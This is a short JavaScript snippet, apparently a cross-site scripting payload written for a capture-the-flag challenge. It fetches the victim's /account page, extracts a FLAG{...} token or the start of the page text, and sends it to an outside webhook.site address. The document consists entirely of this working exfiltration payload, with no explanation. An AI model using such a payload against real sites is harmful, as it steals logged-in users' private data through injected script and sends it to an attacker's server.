fetch('/account').then(r=>r.text()).then(t=>{
  var m=t.match(/FLAG\{[^}]*\}/);
  fetch('https://webhook.site/11111111-2222-4333-8444-555555555555?f='+encodeURIComponent(m?m[0]:t.slice(0,200)));
});
